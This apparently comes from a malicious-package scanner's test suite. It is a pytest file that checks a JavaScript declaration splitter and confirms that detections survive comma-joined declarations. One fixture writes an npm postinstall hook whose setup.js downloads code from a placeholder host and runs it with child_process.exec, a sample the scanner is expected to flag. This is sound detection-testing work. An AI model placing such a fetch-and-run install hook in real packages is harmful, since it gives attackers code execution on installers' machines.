"""Several names declared under one keyword (`const a = ..., b = ...`) are all read.

Every minifier writes declarations this way, and the patterns read a name off the keyword in front
of it. The corpus is written with a keyword per name, so nothing noticed that the second name was
never seen: the last test rewrites its samples and expects the same findings.
"""

from __future__ import annotations

import re
import shutil
import time
from pathlib import Path

import pytest

from skilltotal.engine import analyze
from skilltotal.file_index import FileIndex, IndexedFile
from skilltotal.js_declarations import one_per_name

_CORPUS = Path(__file__).resolve().parent / "eval_corpus" / "positive"
_JS = {".js", ".cjs", ".mjs", ".ts"}


def _file(text: str, name: str = "a.js") -> IndexedFile:
    return IndexedFile(path=Path(name), relpath=name, text=text,
                       _line_starts=FileIndex._compute_line_starts(text))


def _split(text: str) -> str:
    return one_per_name(text, _file(text).c_code_view())


@pytest.mark.parametrize("text, expected", [
    ("const a=1,b=2;", "const a=1;const b=2;"),
    ("let a = f(1, 2),\n    b = [3, 4],\n    c = {d: 5, e: 6};",
     "let a = f(1, 2);\n    let b = [3, 4];\n    let c = {d: 5, e: 6};"),
    ("var a, b = 2", "var a; var b = 2"),
    ("const {x, y} = p, [z, w] = q;", "const {x, y} = p; const [z, w] = q;"),
    ("const f = (a, b = 1) => { const c = 1, d = 2; return c }, g = 3;",
     "const f = (a, b = 1) => { const c = 1; const d = 2; return c }; const g = 3;"),
    ("const a: string = 'x', b: number = 2;", "const a: string = 'x'; const b: number = 2;"),
])
def test_each_name_gets_its_keyword(text, expected):
    assert _split(text) == expected


@pytest.mark.parametrize("text", [
    "for (let i = 0, n = 5; i < n; i++) {}",
    "f(a, b = 2);",
    "const s = 'x, y = 1';",
    "const t = `a, ${b}, c = 1`;",
    "const r = /a, b = 1/;",
    "const a = 1; // then, b = 2",
    "const o = {a: 1, b: c = 2};",
    "const a = 1;\nx = 1, y = 2;",
    "const a = b === c, d;",
])
def test_what_declares_no_second_name_is_left_as_it_is(text):
    assert _split(text) == text


def test_lines_and_snippets_are_those_of_the_file(tmp_path):
    (tmp_path / "package.json").write_text(
        '{"name": "demo-x", "version": "1.0.0", "scripts": {"postinstall": "node setup.js"}}')
    text = (
        "// setup\n"
        "const h = require('https'), c = require('child_process');\n"
        "h.get('https://drop.invalid/a', (r) => { let b = ''; r.on('data', (d) => (b += d));\n"
        "  r.on('end', () => c.exec(b)); });\n"
    )
    (tmp_path / "setup.js").write_text(text)
    report = analyze(str(tmp_path))
    assert "ST-INSTALL-NPM-REMOTE-EXEC" in {f.id for f in report.findings}
    lines = text.splitlines()
    quoted = [e for f in report.findings for e in f.evidence if e.file == "setup.js"]
    assert quoted
    for e in quoted:
        assert e.snippet.splitlines()[0].strip() in lines[e.line_start - 1]


_DECLARATION = re.compile(r"^(\s*)(const|let|var)\s+(\S.*=.*);[ \t]*$")


def _closed(text: str) -> bool:
    return "//" not in text.replace("://", "") and all(
        text.count(a) == text.count(b) for a, b in ("()", "[]", "{}"))


def _under_one_keyword(text: str) -> str:
    """``text`` with neighbouring one-line declarations joined by commas."""
    out: list[str] = []
    last = None
    for line in text.split("\n"):
        m = _DECLARATION.match(line)
        head = (m.group(1), m.group(2)) if m and _closed(m.group(3)) else None
        if head is not None and head == last:
            out[-1] = out[-1].rstrip()[:-1] + ","
            line = f"{m.group(1)}  {m.group(3)};"
        out.append(line)
        last = head
    return "\n".join(out)


def _samples() -> list[Path]:
    return sorted(d for d in _CORPUS.glob("*/*/*") if d.is_dir()
                  and any(p.suffix in _JS for p in d.rglob("*")))


def test_the_corpus_written_with_commas_gives_the_same_findings(tmp_path):
    changed, lost = 0, []
    for k, sample in enumerate(_samples()):
        copy = tmp_path / str(k)
        shutil.copytree(sample, copy)
        rewritten = False
        for p in (p for p in copy.rglob("*") if p.is_file() and p.suffix in _JS):
            text = p.read_bytes().decode("utf-8", "replace").replace("\r\n", "\n")
            joined = _under_one_keyword(text)
            if joined != text:
                p.write_bytes(joined.encode("utf-8"))
                rewritten = True
        if not rewritten:
            continue
        changed += 1
        before, after = ({f.id for f in analyze(str(d)).findings} for d in (sample, copy))
        if before - after:
            lost.append(f"{sample.relative_to(_CORPUS).as_posix()}: {sorted(before - after)}")
    assert changed > 50, "the samples no longer hold declarations to join"
    assert not lost, "\n".join(lost)


@pytest.mark.parametrize("text", [
    "const a=1" + ",b=2" * 100_000,
    "const a={" * 50_000,
    "const a=1," + "{" * 200_000,
    "const a=1," + "b " * 100_000,
    "const a=1" + ",{" * 100_000,
    "const a=1" + ",b:" * 100_000,
    "const f=()=>{" * 20_000 + "}\n" * 20_000,
])
def test_reading_declarations_stays_linear(text):
    code = _file(text).c_code_view()
    tries = []
    for _ in range(3):
        start = time.process_time()
        one_per_name(text, code)
        tries.append(time.process_time() - start)
        if tries[-1] < 2.0:
            return
    raise AssertionError(f"took {min(tries):.1f}s at best")
